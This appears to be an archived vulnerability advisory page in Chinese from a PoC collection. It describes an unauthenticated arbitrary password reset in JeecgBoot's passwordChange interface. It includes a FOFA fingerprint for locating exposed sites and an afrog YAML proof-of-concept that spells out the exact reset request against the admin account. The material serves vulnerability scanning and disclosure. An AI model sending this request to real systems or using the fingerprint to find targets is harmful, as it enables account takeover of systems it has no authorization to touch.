---
title: 'jeecgboot-passwordchange-user-reset-unauth: JeecgBoot 任意用户密码重置'
cve: ''
severity: 高危
type: ''
vendor: jeecg
product: JeecgBoot
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecgboot-passwordchange-user-reset-unauth.yaml
biupoc_url: https://poc.biu.life/ti/Yz49O6HwaFWWfBs2YEkdjXp0iIarNGgxhGoGvjgeT3qk7VjTZi_R9p2LJhftX_Yzo9lj8ofkXv_KBbY5YgguMn_JUqSMiFAHegymiOtE71HD0p1HLncd6ov84CxX-mUAfG0TJtQ
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/JeecgBoot/JeecgBoot%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3passwordChange%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
- https://github.com/jeecgboot/JeecgBoot/issues/8567
- https://cn-sec.com/archives/3623642.html
- https://cn-sec.com/archives/3514505.html
- https://github.com/jeecgboot/JeecgBoot/issues/932
- https://blog.csdn.net/chushudu/article/details/144288507
---

# jeecgboot-passwordchange-user-reset-unauth: JeecgBoot 任意用户密码重置

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Yz49O6HwaFWWfBs2YEkdjXp0iIarNGgxhGoGvjgeT3qk7VjTZi_R9p2LJhftX_Yzo9lj8ofkXv_KBbY5YgguMn_JUqSMiFAHegymiOtE71HD0p1HLncd6ov84CxX-mUAfG0TJtQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JeecgBoot
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

JeecgBoot框架passwordChange接口存在任意用户密码重置漏洞，未经身份验证的远程攻击者可以利用此漏洞重置管理员账户密码，从而接管系统后台，造成信息泄露，导致系统处于极不安全的状态。fofa: body="/sys/common/pdf/pdfPreviewIframe"

## PoC

```yaml
id: jeecgboot-passwordchange-user-reset-unauth

info:
  name: JeecgBoot 任意用户密码重置
  author: zan8in
  severity: high
  verified: true
  description: |-
    JeecgBoot框架passwordChange接口存在任意用户密码重置漏洞，未经身份验证的远程攻击者可以利用此漏洞重置管理员账户密码，从而接管系统后台，造成信息泄露，导致系统处于极不安全的状态。
    fofa: body="/sys/common/pdf/pdfPreviewIframe"
  reference:
    - https://mp.weixin.qq.com/s/G5DiGrVbYKmftBLJ06NmQg
  tags: jeecgboot,unauth
  created: 2024/12/30

rules:
  r0:
    request:
      method: GET
      path: /novat-boot/sys/user/passwordChange?username=admin1&password=admin&smscode=&phone=
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'"success":false') &&
      response.body.bcontains(b'"message":"未找到对应实体"') &&
      response.body.bcontains(b'"code":0') &&
      response.body.bcontains(b'"result":null') &&
      response.body.bcontains(b'"timestamp":')
expression: r0()
```

独立文件：[`pocs/2025/2025_jeecgboot-passwordchange-user-reset-unauth-jeecgboot-任意用户密码重置.yaml`](../../pocs/2025/2025_jeecgboot-passwordchange-user-reset-unauth-jeecgboot-任意用户密码重置.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jeecgboot-passwordchange-user-reset-unauth.yaml
- https://github.com/Sec-Fork/POC-20250106/blob/main/JeecgBoot/JeecgBoot%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3passwordChange%E4%BB%BB%E6%84%8F%E7%94%A8%E6%88%B7%E5%AF%86%E7%A0%81%E9%87%8D%E7%BD%AE%E6%BC%8F%E6%B4%9E.md
- https://github.com/jeecgboot/JeecgBoot/issues/8567
- https://cn-sec.com/archives/3623642.html
- https://cn-sec.com/archives/3514505.html
- https://github.com/jeecgboot/JeecgBoot/issues/932
- https://blog.csdn.net/chushudu/article/details/144288507
